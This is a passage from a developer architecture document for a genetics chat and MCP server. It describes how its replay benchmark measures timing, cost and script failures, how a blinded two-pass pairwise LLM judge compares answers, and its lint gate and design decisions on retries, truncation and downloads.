    The **last** iteration is two cases and only one of them is an absence.
    `llm_service` leaves the loop after a `usage` chunk in exactly four ways: no
    `tool_use` blocks, the `max_tokens` continuation budget exhausted, the
    unfilled-result continuation budget exhausted, or the iteration ceiling. The
    first three ran **no tools**, so that iteration's tool phase is a measured
    **zero** and `iteration_ms` is `model_ms`. Only the ceiling ran tools whose phase
    no following model call ever closed, and reaching the ceiling is exactly what
    appends the `Max tool iterations reached` notice — so tools-after-the-last-usage-
    chunk implies the marker, and there is no false negative from the server. The
    harness therefore imputes the zero only for turns that are `ok` **and** carry no
    marker; an error or timeout mid-turn can land after tools ran with no marker and
    no `done`, and a false *positive* (a model quoting the text back, or the ceiling
    reached on a turn that then answered without tools) yields `null`, the safe
    direction. Collapsing both cases into `null` would drop every single-iteration
    turn — ~36% of production turns — out of `slowest_iteration_ms` and make a slow
    final roundtrip, the one answering against the largest context (median 39k → 117k
    tokens by iteration 7+), structurally invisible. The marker text is a constant in
    `llm_service` (`MAX_ITERATIONS_NOTICE`) and a deliberately separate literal in the
    harness (`MAX_ITERATIONS_MARKER`, since it parses a *remote* server's stream),
    pinned to each other by a test so a rename fails loudly rather than silently
    mis-timing final iterations.
    `tool_phase_ms` stays `null` in **both** cases even though the first one's is
    zero: that column means "a tool phase that was measured", and seeding it with one
    `0` per turn would drag every by-index median toward zero for a reason unrelated
    to how long tools take.
  A **gap** breaks the timeline rather than being papered over: an untimed `usage`
  chunk resets the baseline, so the *following* iteration reports `null` instead of a
  segment silently spanning two iterations (which would also misname
  `slowest_iteration`). That is the same standard the cost path applies when one
  chunk lacks the cache split.
  The per-turn record adds `model_ms_total`, `slowest_iteration`,
  `slowest_iteration_ms` and `iterations_with_model_retries`; the per-arm summary
  adds `iteration_timing`, a distribution over all iterations plus the same broken
  out by iteration index, printed as a timeline table. That table prints **one `n`
  per column**, not one per row — `tool_phase_ms` is `null` for every turn that ended
  at that index, so its sample is strictly smaller than `model_ms`'s at the same
  index — and marks any percentile `distribution()` already flagged as unreliable
  with a `*`, matching the rest of the report. A field the stream did not carry stays
  `null` and is excluded from the distributions rather than imputed as `0`.
  Per-*tool* timing is deliberately not here (`genetics-results-suite-4h6.73` fix 3):
  tools are gathered concurrently with `asyncio.gather`, so per-tool wall times
  overlap and do not sum to the iteration's tool phase.
- **A turn that reaches `done` without a single `usage` chunk is `no_usage_chunks`,
  not `ok`.** Iterations, tokens and cost are all unmeasurable for it, so counting
  its (necessarily zero) `tool_use` blocks would push a fake `0` into the tool-call
  distribution while contributing nothing to any other, diverging the two samples'
  `n` and dragging the tool-call median down. This was reachable before
  `genetics-results-suite-c4s`: the OpenAI path in `llm_service` yields one synthetic
  text block with no usage chunk and no tool_use blocks, so a deployment whose
  `default_provider` was OpenAI reported `tool_calls=0` for every turn. `c4s` now
  refuses `provider="openai"` with a 400 before the stream opens, and the benchmark
  drives that same HTTP endpoint, so the status survives for other no-usage causes
  rather than for this one. `--provider` pins the provider on the request and is
  recorded in the report config. The history stays intact, so the rest of the case
  still runs; it is the status, not an abort, that keeps the turn out of the
  comparison.
- **`--timeout` is a wall-clock deadline per turn**, enforced with
  `asyncio.timeout` around the whole stream. httpx's timeout is per *read*, and
  `sse_starlette` sends a keepalive comment every 15s that the parser drops silently
   — each one resets a read timeout, so a wedged generator could stream keepalives
  (and burn money) indefinitely without ever tripping it.
- **Distributions, not medians.** Every metric is reported as n / mean / p25 / p50 /
  p75 / p90 / p95 / max, because the production distribution is tail-weighted
  (iterations median 2 but p95 8, max 25). A percentile is flagged
  `unreliable at n=<n>` whenever `n * (1 - p) < 1`, i.e. when the sample has no
  observation above it and the "percentile" is just the maximum: p25 and p50 need
  n≥2, p75 n≥4, p90 n≥10, p95 n≥20. The threshold is computed as
  `ceil(100 / (100 - p))`, not `ceil(1 / (1 - p/100))` — the latter makes p90's
  threshold 11 because `1 - 0.9` is `0.09999999999999998` in binary floating point.
  The human summary states N and warns outright below 10 cases.
- **Failures are counted, never dropped.** A turn that errors, times out or hits an
  unreachable target is recorded with its status and message; the remaining turns of
  that case *and that arm only* are recorded as `not_attempted` (the history is
  broken, so they cannot be replayed under comparable conditions). The other arm and
  every other case continue. A whole case that raises out of the worker emits one
  `error` record per `(arm, turn_index)` over its planned turns, in that case's
  alternated arm order — not two `turn_index=0` records, which would under-report
  `turns_attempted` and hide the loss from the per-status table.
- **Script-failure and retry-loop counters read the `script_result` chunk.**
  A code-execution arm scores ~1 tool call by construction, so tool-call count alone
  is a dishonest win condition; the counters exist to price the failure modes that
  offset it. `llm_service` emits one `script_result` chunk per completed
  `run_analysis`, carrying `iteration`, `ran`, `ok`, `status`, `timed_out`,
  `exception`, `limit` and `duration_ms` — metadata only; the script's source and
  output travel in the `tool_result`, not on this chunk. **There is no `exit_code`**:
  the sandbox supervisor answers with a `status` of `ok` / `error` / `timeout` /
  `limit`, so an exit code would be invented rather than measured. `ok` is the
  outcome field.
  **Classification keys on `status`, not on `ran`.** `ran: false` says only that the
  sandbox did not execute the script; it does not say whose fault that was, and
  reading it as "infrastructure" flatters the code arm on the very metric that exists
  to price its characteristic risk. `EmptyScript` (blank or non-string `code`) and
  `SandboxRejected` (a model-chosen `timeout_s` outside 1..120, or oversize code)
  arrive with `ran: false` and are the **model's** doing, so they are counted as
  script failures, in both the numerator and the denominator. Left in the
  infrastructure bucket they produced the exact inversion of the truth: a model
  asking for `timeout_s: 300` twice per case reported
  `failures=0 rate=0.000, sandbox faults=2N`, and a reader concluded the scripts
  never fail and the sandbox is flaky. Genuine faults — restarting sandbox, full
  queue, unminted signing key — stay in `script_infra_errors`, outside the rate, so a
  deploy landing mid-run cannot decide the rollout.
  Every distinct shape is also reported verbatim and individually in
  `script_outcomes`, and the rate is printed with its numerator and denominator
  spelled out beside it:
  `script_failure_rate = (executed_failed + model_rejected) / (executed_ok +
  executed_failed + model_rejected)`. That is what settles `TurnBudgetExceeded`,
  which two reviewers classified in opposite directions — the ~300 s turn budget
  against the sandbox's own 120 s `MAX_TIMEOUT_S`, so a single script cannot trigger
  it. Rather than picking a side invisibly it gets its own bucket
  (`script_budget_exceeded`), in *neither* the numerator nor the denominator, and a
  reader who classifies it differently can redo the arithmetic from numbers already
  on the page.
  A **retry loop** is any non-successful script outcome followed by a further `usage`
  chunk, i.e. a wasted model roundtrip at full context — counted at most once per
  iteration, since two scripts failing in the same iteration still cost exactly one
  extra roundtrip, and not at all when the failure was the turn's last iteration.
  Because the causes are not the same kind of fact, the count is split into
  `retry_loops_script`, `retry_loops_disputed` and `retry_loops_infra` (summing to
  `retry_loops`), attributed by precedence script > disputed > infra so a wasted
  roundtrip is never credited to the platform when the model's own script also
  failed. It over-counts in one known way, in the safe direction: if one of two
  *parallel* scripts fails while the other succeeds, the next roundtrip is booked as
  a retry loop even though the model may simply be consuming the successful result.
  That penalises the code arm, so it is left rather than guessed at.
  An arm that emitted no `script_result` chunk at all reports `null` and prints
  `NOT MEASURED` with the reason, deliberately *not* `0`, which would read as
  "measured, no failures" — expected for an arm whose profile has no code-execution
  tool. The `NOT MEASURED` branch keys on `script_runs is None`, never on
  `script_failure_rate is None`: the rate is also `None` for an arm that *was*
  measured and ran zero scripts, and printing that as unmeasured would defeat the
  whole point of distinguishing the two states.
  The SSE dispatch in `chat_api.py` is an `if/elif` chain with no default, so the
  chunk needs an explicit branch there; without it `llm_service` would emit it
  perfectly well and the harness would still print `NOT MEASURED`.
- **Every `ok` turn also records `user_question` and `final_answer`**, the two things
  the quality judge below needs. `final_answer` is the text blocks *after the last
  `tool_use` block* of `message_content` — what the user is left with, not the running
  commentary and not the tool trace. `user_question` comes from the replayed dataset
  and is therefore identical on both arms, which is what makes a pair a pair. They are
  in the report so a saved run can be judged later without replaying anything.
- **Every `ok` turn records its whole tool-call sequence** in `tool_calls_detail` — one
  entry per `tool_use` block of `message_content`, in emission order, with `tool_calls`
  defined as its length so the count and the listing cannot disagree. Arguments are kept
  **verbatim and untruncated**, `run_analysis`'s entire script included: a count says one
  arm made one call where the other made six and cannot say whether that call asked for the
  right thing. Tool *results* are deliberately not recorded — one call can return thousands
  of rows, and the question this answers is what the model **asked for**.

  Two fields come from the SSE stream's *ordering* rather than the `done` chunk, which
  flattens every iteration's blocks into one list with no boundary between them: `iteration`
  (the roundtrip a call belongs to — without it, six calls in one parallel iteration are
  indistinguishable from six iterations of one call each, which was ambiguous on 46 of 106
  turns of the 2026-08-19 run) and, for `run_analysis` only, `script_duration_ms` /
  `script_status` from its `script_result` chunk, correlated by `tool_use_id`. **No other
  tool is timed on the wire**: an iteration's calls are dispatched with `asyncio.gather`, so
  only the whole phase is measured. `attach_call_metadata` correlates on `id` alone and
  never takes arguments from the streamed copy — `llm_service` rewrites that copy before
  emitting it (substituting `search_scientific_literature`'s backend, stripping
  `run_analysis`'s model-invented `user`/`session_id`), so it is what the server ran rather
  than what the model asked for. Absent stays absent: against a server that emits no
  `tool_use` chunks the keys are simply missing, never imputed.

  `secret=true` does not redact any of this. `llm_service` omits tool input from its log
  line, not from the `done` chunk.
- **Output** is a JSON report (`--output`) carrying the config, the per-case arm
  order, the matched-pair headline summaries, the unmatched per-arm marginals and
  every individual turn record (including the per-iteration usage detail and the two
  fields above), plus a human-readable summary on stdout. When `--judge` ran, the
  report also carries a `judging` block and the summary prints its section.
- **A 429 aborts the run** rather than being recorded as one broken turn. It is not a turn
  failing, it is the server refusing everything from here on, and the turns already replayed
  keep their cost while every later turn of their cases cascades to `not_attempted` —
  measured against the default `RATE_LIMIT_PER_HOUR=20`, a 20-case run saved a report that
  still looked complete (20 cases, both arms, correct `arm_tools`) while carrying 8 of 53
  matched pairs. `RateLimitedError` is the one exception the "a broken turn must not abort
  the run" handler re-raises; `main()` exits 2 after computing the plan's request count and
  printing the `RATE_LIMIT_*` values that would cover it.

### Per-question scorecard

`scripts/benchmark_scorecard.py` reads a saved report and re-measures nothing, so it is free
to run and re-run. The default view is one row per case, both arms side by side, over wall
clock, USD, tool calls and the judge's pairwise verdict — the distributions answer "which arm
is cheaper", not "on which questions".

A case whose turns did not all succeed on **both** arms is marked and excluded from the
totals, with the reason printed: an arm that aborted early spent less of everything, and
summing it beside one that finished scores failure as efficiency. A report containing 429s
is called out above the table for the same reason. The judge column is a tally of pairwise
verdicts, never a score — `pairwise_judge` picks a winner or a tie per turn and produces no
per-arm scale to put in a column.

`--tools` prints each case's ordered call sequence with arguments. `--transcript` puts the
two arms in **two columns aligned turn by turn**, with the timing that explains each turn
above its calls: model time vs summed tool phases, the slowest iteration, script attempts and
failures by shape, and the retry loops a failed script bought. Both elide long arguments
visibly (`…`) and point at the `jq` that yields the whole value. `tool phases` sums the
per-iteration phases and is **not** the sum of per-call durations, which nothing measures; a
`+` marks a total some iteration's phase was missing from.

`--markdown FILE` writes the same conversations as a document instead of a terminal view
(`-` for stdout, `--case` to restrict it): per case and turn, the question, each arm's timing
line, every tool call with its arguments **whole**, and both final answers verbatim, followed
by the judge's verdict with the reasoning from both presentation orders. It also writes
**one file per arm** beside it — `FILE.<arm>.md`, the same cases and questions with only that
arm's calls and answers — because the paired document answers "why did this case go
differently" while a single arm's file is what is read alone or diffed against the same arm
from another run, where the other arm's calls are noise. A one-arm file still carries the
case's comparability line and the pairwise verdict naming the other arm: the property being
reported belongs to the **pair**, and a one-arm file that dropped it would present an arm
whose partner fell over as a clean run. `-` prints the paired document only, since a single
stream cannot be three files. The elision is what
the file exists to remove — the two column views are width-bound, and a `run_analysis` script
is precisely the argument that never fits, so an argument's fence grows past any backticks
inside it rather than the value being cut. Prose the answer-slicing rule
discarded is printed **where the model wrote it** — before the first call, or after the call
it followed — rather than appended, since "written after call 3" is most of what it means; a
report predating its capture says so instead, and names re-running as the fix. When the run
was made with `replay_benchmark --capture-thinking`, each iteration's summarized reasoning
appears in the
call list immediately **before** the calls it produced — collected at the top of a turn it
would answer nothing — and iterations that called no tool, the final answering one included,
show their reasoning after the calls. What a saved report cannot supply is stated in the
document itself rather than left to be discovered: **tool results are not recorded**, except
`literature_results` for a literature call (see § Replay Benchmark), and
assistant prose written before a turn's last tool call was discarded at capture by
`final_answer_split` with only its length kept, so a turn that lost text says how much.
- Authentication, when the target requires it, comes from `$REPLAY_AUTH_TOKEN` and is
  sent as a bearer token; it is never written into the report or logged.

## Paired Quality Judging

`scripts/pairwise_judge.py` answers the half of the descoped `genetics-results-suite-4h6.23`'s
kill criterion the benchmark's own metrics cannot: "must not **regress** quality". It is
**off by default** (`--judge` on the benchmark, or
`python -m genetics_mcp_server.scripts.pairwise_judge --report <file>` over a report
already written) — a run produces cost and latency numbers with no judge call at all.

- **Paired, not absolute — and deliberately not the Conversation Analysis rubric.**
  `analyze_conversations` scores one conversation at a time on a 1–5 rubric; it was
  built for sampling and for tracking quality over time. Scoring each arm absolutely
  and comparing means is a weak test here: the rubric is coarse, the expected
  between-arm difference is small, and per-question difficulty dominates the score, so
  a real regression sits inside the noise at the `n` a local run produces. Judging the
  two answers to the *same* question side by side cancels that difficulty. The absolute
  rubric remains worth adding later — it is the only thing comparable with historical
  production numbers — but it answers a different question and is not blocking.
- **The input is the harness's own matched pairs.** `matched_pairs()` already keeps
  only the `(case_id, turn_index)` keys that came back `ok` on *both* arms; the judge
  calls it rather than re-deriving the set, so the pairing rule ("an arm is not
  rewarded for failing on the hard turns") has one definition.
- **Blind, and the arm cannot leak through the content.** The judge sees the user
  question, the earlier *user* turns of that case for context, and two answers labelled
  only "Answer 1" and "Answer 2". No arm name, tool profile, model or mechanism appears
  in the prompt, and only the **final answers** are shown — never the tool trace. That
  choice is the point rather than a simplification: a `run_analysis` call carrying
  Python identifies the code arm outright and a screenful of `get_*` calls identifies
  the all-tools arm, so blinding the judge while showing it the trace would be theatre.
  The cost is stated rather than hidden — the judge cannot see that one arm reached its
  answer through six roundtrips and the other through one — and it is accepted because
  efficiency is what the benchmark measures *exactly*, while the judge is asked only
  about the thing no metric can see. Prior *assistant* turns are withheld for the same
  reason: they differ per arm. Answers over 12,000 characters are elided in the
  **middle** (head and conclusion preserved) and the count is reported **per arm**, not
  as a pair count: the rule is applied identically to both arms but does not *fire*
  equally, and "6 pairs were elided" reads as symmetric information loss when it can
  mean one arm was judged on a third of what it wrote and the other on all of it.
- **The answer-slicing rule is not neutral between the arms, so its cost is measured.**
  The "final answer" is the text after the **last** `tool_use` block, which is right for
  intermediate commentary ("let me query BigQuery for that") and wrong for substantive
  content that happens to precede a late tool call — a turn that lays out a table, calls
  one more tool and closes with "In summary, yes." is judged on the closing sentence, and
  a turn whose last block *is* the `tool_use` is judged on nothing. An arm that makes one
  **early** call keeps nearly all its prose; an arm whose last call is **late** loses
  whatever it wrote between calls, and nothing in the win/loss table can distinguish that
  handicap from worse answers, because `answer_chars` and the whole length diagnostic are
  computed on the already-sliced text. So `final_answer_split` returns the number of
  characters it discarded, `replay_benchmark` records it per turn
  (`final_answer_dropped_chars`), and the report prints the **per-arm median** beside the
  length check. Materially different medians mean the verdict is partly measuring this
  rule rather than answer quality.
- **Judged both ways, and a disagreement is a tie.** Position bias in pairwise LLM
  judging is large, so every pair is judged twice with the answers swapped. A pair is a
  win only when **both** orders name the same answer; both-tie, one-tie-one-winner and
  the two orders naming *different* answers are all ties, reported separately
  (`tie_agreed` / `tie_unstable` / `tie_position_flip`) so an unstable verdict is
  visible rather than averaged away. `tie_position_flip` is the direct measurement of
  position bias in the run. This doubles judge cost and is the cheapest defence there
  is.
- **The presentation order is seeded from the pair, not drawn at random.** Which arm is
  shown first in pass 1 is `sha256("<case_id>|<turn_index>")` — not `hash()`, whose
  per-process salt would make the same report judge differently on every run, and not a
  global RNG, whose draw depends on how many pairs happened to precede this one. With
  both-ways judging the order cannot change a verdict, so this is not the primary
  defence; it is what makes a run reproducible, fixes which order is attempted first so
  a pair whose second pass fails is not resolved from an arbitrary position, and is
  recorded per pair.
- **Ties are first-class** in the prompt and in the report. Forcing a winner on two
  equally good answers manufactures signal.
- **The distribution is reported, never a bare win rate**: wins per arm with clear /
  slight / **none** margins (they sum to the win count — a win *can* carry `none`, since
  the weaker of the two passes' margins is quoted and an unrecognised strength word
  normalises to it; the words the judge actually used that were not recognised are
  listed rather than dropped), ties split by kind, unresolved pairs, and per-pair detail
  carrying both passes' verdicts and the judge's own one-line reason — because the
  criterion is about the **loss tail**, which is reported in **both directions** rather
  than assuming from the arm order which arm is the candidate, and only reads as a list.
  The rate is accompanied by an exact two-sided **sign test** over decisive pairs (ties
  excluded, not split), and below `MIN_DECISIVE_PAIRS` — 6, the smallest n at which a
  sign test can reach p ≤ 0.05 *at all* — the report prints
  `NOT CONCLUSIVE AT ANY OUTCOME`, **no p-value and no win rate**: "1 win = 100.0% of
  decisive" above a NOT CONCLUSIVE line is exactly the solid-looking number the rule
  exists to forbid. The same power rule travels with every **restricted** table into the
  saved JSON (each carries `underpowered` and the threshold), so the printed report and
  the JSON cannot disagree about whether a number is quotable.
- **Ties are a statement about the instrument, not only about the arms**, and the report
  says so where they are printed. Every tie counts toward passing "must not regress", but
  a large `tie_position_flip` count means position moved this judge more than the answers
  did — i.e. a regression of that size *could not have been detected*, which is not the
  same as there not being one.
- **A failed or unparseable judge call leaves the pair `unresolved`**, in neither the
  win nor the tie totals, and the second call is skipped when the first already failed.
  A pair judged once is a pair judged from one position.
- **The known confounds are measured, not assumed away.** Pairwise judges favour
  length, so the report states how often the longer answer won and each arm's median
  answer length — computed on the text **as shown to the judge**, after middle-elision,
  because 40,000 and 20,000 characters both arrive as 12,000 in the prompt and the one
  diagnostic whose job is to warn "your judge is rewarding length" must not report a
  difference elision had already removed. The raw medians are kept beside them, labelled
  as the lengths the judge did *not* see.
- **Provenance markers are detected, never scrubbed — and the audit states its own
  asymmetry where the numbers are.** Text in which an answer names its own machinery
  ("I ran a script", "the sandbox", a Python fence, and the iteration-cap notice
  `[Max tool iterations reached]`, which survives the slicing rule verbatim and is a
  near-perfect tell for the many-roundtrip arm) is detected per answer, counted **per
  arm** — a pooled `sandbox=7` cannot say whether all seven were the same arm's, and
  one-sidedness is the entire question — and the whole win/loss/tie table is printed a
  second time over the pairs where **neither** answer carried any. Such text is
  deliberately **not** scrubbed: rewriting an answer changes what is being judged, and a
  regex editing model prose will eventually delete something load-bearing. The printed
  block states that the marker list **is asymmetric and cannot be otherwise** — most
  markers are tells for the arm that writes code, and no phrase reliably marks an answer
  assembled from many small tool calls — so the restricted subset drops one arm's pairs
  preferentially and a gap between the two tables is evidence about the **judge**, not
  about the arms. (The `artifact` pattern is deliberately narrow: in genetics prose
  "artifact" means a spurious signal far more often than a sandbox file, and a bare
  `\bartifacts?\b` fires on both arms, shrinking the clean control subset for a reason
  that has nothing to do with guessing an arm.)
- **A pair the harness broke is not a pair an arm lost.** An answer that could not be
  extracted is shown to the judge as empty and reads as a loss, which is right for a turn
  that answered nothing and wrong for an extraction failure — and eight one-sided empty
  answers are enough to manufacture a clean sweep with a significant p-value. So pairs
  carrying an empty answer get the same treatment provenance gets rather than a footnote:
  the whole table again over the pairs where **both** arms produced text, with the same
  power rule. Empty answers are further split by whether the turn *had* produced text
  before its last tool call, which separates a silent model (a quality finding) from the
  slicing rule having thrown the answer away (a bug). Judging is refused outright when
  **every** matched pair is missing at least one arm's answer — not only when both are
  missing, since the half-missing case is the catastrophic one.
- **Cost is its own line item, priced before it spends.** Judging is Opus-5 spend on
  top of the benchmark's (~$2.01/turn × 2 arms), doubled by the second pass. The
  estimate is printed **before the first call** — exactly, from the prompts that will
  actually be sent, with output priced at the `max_tokens` ceiling so the USD figure is
  an upper bound; `--dry-run --judge` prints a *nominal* estimate over the turn count
  since no answer exists yet. A judge model `cost.has_pricing()` cannot match reports
  `NOT PRICED` rather than a guess. After the run the actual spend is priced from the
  API's own usage counts and printed in the footer as a **separate** figure that is
  never folded into any arm's `cost_usd`: the arms' USD is what the answers cost, the
  judge's is what grading them cost.
- **The benchmark stays write-free.** `secret: true` is unchanged and the judge reads
  the harness's in-memory (or saved) transcripts, so no replayed turn is written into
  any chat history. `analyze_conversations` is not run in this environment, but the
  reason survives: the moment this points at a deployment whose history *is* sampled
  into the next `eval_dataset.json`, replayed turns would corrupt the sample.

## Literature Evidence Judging

`scripts/literature_judge.py` measures how critically a chat turn appraises the literature it
cites. Unlike the conversation-analysis judge, it reads each answer **beside the persisted
literature tool results** (`search_scientific_literature`, and `launch_subagents` calls with a
`literature_review` task), which is the only way to see a claim that is absent from its record,
a dropped Perplexity hedge, or a memory sentence welded to a search citation. The prompt is
`LITERATURE_EVIDENCE_JUDGE_PROMPT` in `conversation_prompts.py`; its eight categories are those
of the human review in genetics-results-suite `docs/research/literature-critical-evaluation/`,
whose labelled findings and counter-examples it is calibrated against. `--db` is the baseline
over prod turns (one read-only `kubectl exec` of `chat_history.db`, cached locally),
`--calibrate dev|heldout` scores agreement on one half of the labelled turns, and `--report`
scores a replay JSON. The replay input shape, the agreement definition and the calibration
hazard (labels made on a truncated dump; only persisted turns are scored; a `VOID` line in a
review file retires a label the full record overturned) are in the module docstring. Each
literature result is shown to the judge up to the answering model's own tool-result cap
(`mcp_max_result_size`), so the judge never reads less of the record than the claim was written from.

## Development Workflow

- **Issue tracking**: beads (`bd`) tracks epics and tasks in `.beads/`, synced with git
- **Feature planning**: new features go through architecture exploration (`~/.claude/agents/architecture-explorer.md` — a user-level agent, not checked into any repo) which proposes 3 alternatives, then the selected approach is broken into ultrafocused subtasks in beads
- **Task execution**: work through subtasks via `bd ready`, updating status as you go

## Lint gate

`scripts/lint-staged.sh` runs `ruff check` and then `ruff format --check` over the
**staged** Python files from the `pre-commit` hook and **fails the commit** when either
reports anything. `git commit --no-verify` is the bypass. It is the one pre-commit check
that blocks; `scripts/check-doc-drift.sh` only warns. The gate checks formatting rather
than applying it: a hook that rewrites files behind the commit stages something the author
never saw, so an unformatted file is fixed with `ruff format <file>` and re-staged. The
format half is switched on by the tracked `.ruff-format-gate` file at the repo root.

The hook scripts are not this repo's own: `scripts/lint-staged.sh`, `scripts/install-git-hooks.sh`
and `scripts/doc-drift-lib.sh`, plus `scripts/doc_blocks.py`, the renderer `gen-doc-blocks.py` imports, are copies genetics-results-suite's `scripts/vendor.py` writes
(`configs/vendored.yaml` there). Edit them in that repo; only the rules in
`scripts/check-doc-drift.sh` are maintained here.

- **Staged, not repo-wide.** A finding in a file the commit does not touch never blocks it.
  The other side of that coin is that a pre-existing finding is only ever cleared by
  touching its file; `scripts/lint-staged.sh --all` runs the repo-wide check.
- **The working tree, not the index.** It lints the working-tree copy of each staged path,
  because doing it properly means materialising the index somewhere and a hook that stashes
  can lose work if interrupted. The difference shows only when a file is partially staged,
  and that case is detected and printed rather than left to be found later.
- **Resolving ruff:** this checkout's `.venv`, then the **main checkout's** (a worktree has
  none of its own), then `PATH`, then `uvx ruff@<pin>`. With none of those it **fails the
  commit** rather than passing it unchecked — a gate that skips when its linter is missing
  is indistinguishable from a clean commit. A resolved ruff that is not the pinned version
  warns and proceeds.

The rule set matches the sibling repos, because the same gate runs in all five and a
per-repo rule set means the same file passes in one and fails in the next. Neither hook
runs until `scripts/install-git-hooks.sh` has been run once in the clone; `core.hooksPath`
is local git config that no clone carries, and it is shared across worktrees, so that one
run covers every worktree too.

## Documentation

- `README.md`: Installation, quick start, the main environment variables, development and the lint gate (the tool reference is "Available tools" above)
- `.env.example`: All configuration variables
- This document: Architecture and implementation details

The `<!-- BEGIN GENERATED -->` blocks in this document are written by `scripts/gen-doc-blocks.py`
from the code they enumerate; edit the source, or the script for the hand-kept descriptions it
holds, then re-run it. `tests/test_doc_blocks.py` fails while any block is stale.

## Architecture decisions

1. **Shared tool definitions**: Single source of truth in `definitions.py` prevents drift between MCP and LLM service
2. **Async throughout**: All I/O uses async/await for concurrent tool execution
3. **Graceful degradation**: External service failures don't crash the server; fallbacks are used where available
4. **Streaming responses**: Chat API streams tokens via SSE for responsive UX. Multiple event types (`content`, `thinking`, `usage`, `script_result`, `image`, `error`, `done`) provide real-time feedback. Context usage tracking via `usage` events enables the frontend to show a live progress bar of context window consumption (see SSE event types section).
5. **Agentic loop**: LLM service supports multi-turn tool use with configurable iteration limit
6. **Retry on transient errors**: Anthropic API calls are retried up to 3 times with exponential backoff (1s, 2s, 4s) for transient errors. Retryability is detected two ways because of a streaming quirk: connection errors and `APIStatusError` with HTTP status 500/502/503/529, **and** by the error type carried in the body (`overloaded_error`, `api_error`, `internal_server_error`). The latter is essential — errors that arrive mid-stream (after the SSE connection returns HTTP 200) surface as a base `APIStatusError` with `status_code=200`, so status-code matching alone misses them (`anthropic_error_type()` in `llm_service.py` reads the real type from the body). If text was already streamed before the error, the user is notified with a "[Connection interrupted, retrying...]" message. When retries are exhausted, `_classify_error` (in `chat_api.py`) maps the error to a user-facing message keyed on the same body type: overload → "Claude is temporarily overloaded… please wait a moment and resend"; internal/upstream → "Claude had a temporary upstream error." A prompt over the model's context window arrives as a plain `BadRequestError` like any malformed body, so `_classify_error` reads `prompt is too long` out of the message and says the conversation is too long rather than "Invalid request sent to LLM service." — which sent the user looking at what they typed instead of at the length of the conversation. An attached image over the model's 8000-pixel cap is the same 400 and is named the same way; it rides in the first message and is replayed every turn, so the message says to start a new chat with a smaller copy. An exhausted API usage limit is a third 400 of that kind: the message says the limit is reached, when access returns if the provider said so, and that retrying will not help. Non-retryable errors (auth, bad request, rate limit) propagate immediately.
7. **Result truncation**: Large responses are truncated with warnings to prevent context overflow. The cap is `settings.mcp_max_result_size` (50,000 chars) applied to the serialized tool result in `llm_service.py`. The notice is built by `_truncation_notice()`, which re-attaches the `artifacts_retained_in_clear` warning when the pre-truncation result carried it — a `run_analysis` result's `output` is script-controlled up to 64 KiB, so without that a script could both provoke the exposure condition and print ~50 KB to cut its own security warning out of the prefix (`_render_analysis` also orders that field ahead of `output` for the same reason; the two defences are independent because only the first depends on serialisation order) — and which states that what survives is an ordered PREFIX rather than a sample, that entire categories may be invisible, and that the result must not be used to count, to enumerate, or to conclude absence — pointing instead at narrower arguments, `summarize=true`, or the download link. Its item count comes from `_count_result_items()`, which understands every shape the data tools return (`results`, `rows`/`total_rows`, and `n_cs`/`cs`); counting only `results` previously dropped the count for exactly the credible-set summaries, degrading the notice to a bare "response too large". The system prompt carries the matching rule (`config/defaults.py`, under Tool Usage Guidelines). Truncation is positional, so it interacts badly with server-side row ordering: an unfiltered `get_credible_sets_by_qtl_gene` for a well-studied gene returns thousands of rows sorted by chromosome/position, and the tail — which may be the only rows of the requested data type — is cut before the model sees it. This produced a real wrong answer ("no caQTL rows at all" for IL7R, which in fact has 3,058). The fix is to filter server-side: the `data_types` parameter on `get_credible_sets_by_gene` / `_by_variant` / `_by_qtl_gene` is now a real API query parameter (previously it was sent and silently ignored by the results-api, which is also why the truncation was reached), and the results-api rejects undeclared query parameters with 422 so this class of drift cannot recur silently. `get_credible_sets_by_qtl_gene` also now defaults `summarize=True`, matching its sibling credible-set tools; it was the only one defaulting to variant-level rows, which is how a routine gene query reached 1.57 M chars. The summary is credible set-level, sorted by `mlog10p` and grouped by `data_type`, so what truncation drops is the weakest-signal tail rather than an entire chromosome's worth of rows. **A credible set is keyed by `(resource, dataset, trait, cell_type, cs_id)`, never by `cs_id` alone** — `cs_id` is unique only within one dataset's fine-mapping run of one trait in one cell type. caQTL `cs_id`s are derived from the chromatin peak and recur in every cell type the peak was tested in; eQTL Catalogue `cs_id`s like `ENSG00000187608_L1` recur across QTD studies. `_summarize_credible_sets_simple` grouped on `cs_id` alone, merging those into one row each: for IL7R caQTL it reported 46 credible sets across 9 cell types where the data holds 129 across 13, and PCSK9 caQTL came out at 78 instead of 359. Both aggregations now run in a single `group_by` on the full key — joining them would have to match on `cell_type`, which is null for GWAS, where `null != null` silently drops rows. `_summarize_credible_sets_trait` (used only by `get_credible_sets_by_phenotype`, a single resource and phenotype per call) is unaffected, since `cs_id` genuinely is unique in that scope. The summary also carries a `counts` block (`_summary_counts`) of per-data-type distinct totals — credible sets, associations (variant-level rows, matching an equivalent BigQuery `COUNT(*)`), variants, traits, cell types, datasets, plus `n_peaks` from `trait_original` for caQTL, whose molecular trait is a chromatin peak. It is emitted before `cs` in the dict so it survives truncation: at ~500 bytes for all data types it always fits, which means "how many peaks / cell types / associations" is answerable even on a result 28x over the cap, instead of the model counting whatever credible sets happened to fit
8. **Downloadable results**: Tools returning tabular data include `INCLUDE_IN_RESPONSE` download links. Direct API URLs are used for genetics API tools that support TSV format; other tools (BigQuery, LD, summary stats) have their results converted to TSV and stored on disk, served via `/chat/v1/downloads/{id}`. The `_download_url` and `_download_data` hints in tool results are processed by `_process_download_hints()` in `llm_service.py` before being sent to the LLM. All download links use relative URLs (e.g., `/api/v1/...` or `/chat/v1/downloads/...`) so they work correctly regardless of deployment domain. `INCLUDE_IN_RESPONSE` is placed at the front of the result dict so it survives JSON truncation for large results. For BigQuery, trailing SQL `LIMIT` clauses are stripped and `max_rows` is set to 100,000 so the download contains the full result set even when the LLM only displays a subset. The BigQuery proxy (`genetics-results-db`) enforces `MAX_ROWS=100000` as a hard cap. **A download failure is never silent.** `_process_download_hints` used to catch bare `Exception`, log a warning and return the result with `_download_data` already popped, which produced no link, no error to the user and no error to the model — indistinguishable from a result that never warranted a download, so nobody reported it. That hid the identical positional-rows defect twice (`bef`, then `buc` months later). Two things now hold: (1) `_convert_to_tsv` validates both shapes up front — including `filename`, which is `json.dump`ed into the sidecar *after* the `.tsv` is written, so a non-`str` would raise past the allow-list and orphan the data file — and raises `DownloadShapeError` (a `TypeError` subclass) naming the expected and the observed shape; (2) three failure modes are caught, each with its own ERROR log token and its own user-visible `INCLUDE_IN_RESPONSE` note, and **none of them is fatal to the chat turn**. A `DownloadShapeError` is logged as 